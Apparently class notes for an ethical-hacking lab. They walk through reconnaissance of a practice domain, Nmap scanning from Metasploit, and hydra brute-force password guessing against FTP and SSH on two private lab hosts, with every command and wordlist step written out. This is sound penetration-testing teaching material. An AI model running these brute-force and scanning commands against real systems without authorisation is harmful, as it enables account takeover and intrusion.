# Day 1
* Choose a lab setup (for after class setup)
## Reconnaissance 
* Capture user information to build user list
* As we go populate artifact sheet https://docs.google.com/spreadsheets/d/1YprfmzROSUkqpAfGRdNfcSO8mM0FarOXRJ6gg8rVGdg/edit?usp=sharing
## Recon of website expsec.us
* Collect social media or public data
## Load Kali 
* Load user list into Kali with wget https://ceh-v11-20220609.s3.amazonaws.com/expsecusers.txt
* cat expsecusers.txt 
## Load password list into Kali
* https://www.kali.org/tools/seclists/
# Homework: test lab setup & shutdown machine after testing
# Day 2
## Scan host
* msfconsole
* color true
* db_nmap -sS -A 10.0.0.10-21
* db_services
## Vulnerability analysis and data collection

## Scan, Colllect & Document what services are we running on victims?
### Victim IP addresses: 10.0.0.10 & 10.0.0.21 (2)
### Using Metasploit and Nmap together as a scanner
* 
* IN KALI
* 	@ $
* 		bash
* 		sudo -i
* 	@ root
* 		msfconsole
* 	@ msf6>
* 		color true
* 		db_nmap -sS -A 10.0.0.10-21
* 		services
* 
* Document
* IN Artifact repository Manually (google sheet/ your copy and paste)
* 	Copy output to Vuln tab (still unconfirmed)
* 	Reformat
* 
* IN KALI
* 	@ msf6>
* 	exit
* 
* !!!done!!!
* 
* Upload large password lists & expsec possible user list
* 
* IN KALI
* 	@ root
* 	apt -y install seclists
* 	seclists -h
* 
* Upload expsec possible user list & custom password list
* Shortcut: I put cleaned expsec (this takes planning & process)
* 
* User list on AWS S3
* ` Using wget & moving into correct directory
* 
* IN KALI
* 	@ root
* 	wget https://ceh-v11-20220609.s3.amazonaws.com/expsecusers.txt
* 	mv expsecusers.txt /usr/share/seclists/Usernames/
* 	
* 	wget https://ceh-v11-20220609.s3.amazonaws.com/expsec-passwords.txt
* 	mv expsec-passwords.txt /usr/share/seclists/Passwords/
* 
* !!!done!!!
* 	
* Password Guessing against 2 targets running FTP & SSH
* ` Using hydra
* From Scan: Port 21 & 22 are open on .10 & .21
* From seclist we have multiple list (one real short, one fake because the lab can't take 122 hrs)
* make a targets list
* 
* IN KALI
* 	@ root
* 	echo '10.0.0.10:21' >> targetsFTP.txt
* 	echo '10.0.0.21:21' >> targetsFTP.txt
* 	echo '10.0.0.10:22' >> targetsSSH.txt && echo '10.0.0.21:22' >> targetsSSH.txt
* 	
* 	cat targetsFTP.txt
* 	cat targetsSSH.txt
* you are in /usr/share/seclist (you should see 2 target files)
* 	ls
* 
* Use 1 famous list of passwords & a custom list
* How long does first take?
* 
* hydra -L ./Usernames/expsecusers.txt  -P ./Passwords/xato-net-10-million-passwords-100.txt -M targetsFTP.txt ftp
* hydra -L ./Usernames/expsecusers.txt  -P ./Passwords/expsec-passwords.txt -M targetsFTP.txt ftp	
* 
* hydra -L ./Usernames/expsecusers.txt  -P ./Passwords/expsec-passwords.txt -M targetsSSH.txt ssh	
* 	
* do we get?
* Document
* IN Artifact repository Manually (google sheet/ your copy and paste)
* 	Copy output to Vuln tab (still unconfirmed)
* 	Reformat
* 
* !!!done!!!	
* 
* Vulnerability search
* 
* 
* Exploit
* Well we got SSH so we can do anything.
* 
* 
* 
* 
* Each account gives us Step in escalation chain:
* / NIX=Root
* User accounts have trust/ access to more
* Switch to unpatched service
* NET STOP